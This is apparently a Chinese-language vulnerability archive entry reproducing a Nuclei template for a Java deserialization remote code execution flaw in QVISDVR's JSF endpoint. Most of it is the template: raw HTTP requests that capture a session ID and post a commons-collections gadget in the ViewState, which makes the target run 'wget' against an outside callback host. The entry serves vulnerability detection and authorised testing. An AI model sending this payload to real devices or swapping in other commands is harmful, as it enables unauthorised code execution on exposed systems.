---
title: 'qvisdvr-deserialization-rce: QVISDVR JSF Deserialization - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: qvisdvr
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/iot/qvisdvr-deserialization-rce.yaml
biupoc_url: https://poc.biu.life/ti/Ra2rHSDOEM0M-4sAzzDRqf2PfZI8P9N_NhzS30i8g-jYEYrEbFXJX0zfGPUkBEEdVXkI-E2pXo_gzcaNrWlSWUhUrMu-XOpPECk3xy6dWl5l0wJIi5-owSHG
references:
- https://github.com/advisories/GHSA-4m7c-hhxj-qr83
- https://nvd.nist.gov/vuln/detail/CVE-2021-41419
- https://github.com/projectdiscovery/nuclei-templates/blob/master/iot/qvisdvr-deserialization-rce.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2021/CVE-2021-41419.yaml
- https://twitter.com/Me9187/status/1414904314368348163
- https://gist.github.com/Meeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee/712ac36c8a08e2698e875169442a23a4
---

# qvisdvr-deserialization-rce: QVISDVR JSF Deserialization - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Ra2rHSDOEM0M-4sAzzDRqf2PfZI8P9N_NhzS30i8g-jYEYrEbFXJX0zfGPUkBEEdVXkI-E2pXo_gzcaNrWlSWUhUrMu-XOpPECk3xy6dWl5l0wJIi5-owSHG) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：qvisdvr
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

QVISDVR Java-Deserialization was discovered, which could allow remote code execution.

## PoC

```yaml
id: qvisdvr-deserialization-rce

info:
  name: QVISDVR JSF Deserialization - Remote Code Execution
  author: me9187
  severity: critical
  description: |
    QVISDVR Java-Deserialization was discovered, which could allow remote code execution.
  reference:
    - https://twitter.com/Me9187/status/1414606876575162373
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77
  metadata:
    max-request: 2
  tags: qvisdvr,rce,deserialization,jsf,iot,vuln

http:
  - raw:
      - |
        GET /qvisdvr/ HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
      - |
        POST /qvisdvr/index.faces;jsessionid={{token}} HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        javax.faces.ViewState={{generate_java_gadget("commons-collections3.1", "wget http://{{interactsh-url}}", "base64")}}

    extractors:
      - type: regex
        name: token
        group: 1
        internal: true
        part: header
        regex:
          - "JSESSIONID=(.*)"

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol
        words:
          - http

      - type: status
        status:
          - 500
# digest: 4a0a00473045022072dc7e92a521ac0cd8dffb74466f745673d55202433f342294b5c76c4ab92ef7022100e2dd1c2f0acf66759ea609346b0055f278202ef4bfcd7d8c24f3ab55bf203385:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_qvisdvr-deserialization-rce-qvisdvr-jsf-deserialization-remote-code-execution.yaml`](../../pocs/2025/2025_qvisdvr-deserialization-rce-qvisdvr-jsf-deserialization-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/iot/qvisdvr-deserialization-rce.yaml
- https://github.com/advisories/GHSA-4m7c-hhxj-qr83
- https://nvd.nist.gov/vuln/detail/CVE-2021-41419
- https://github.com/projectdiscovery/nuclei-templates/blob/master/iot/qvisdvr-deserialization-rce.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2021/CVE-2021-41419.yaml
- https://twitter.com/Me9187/status/1414904314368348163
- https://gist.github.com/Meeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee/712ac36c8a08e2698e875169442a23a4
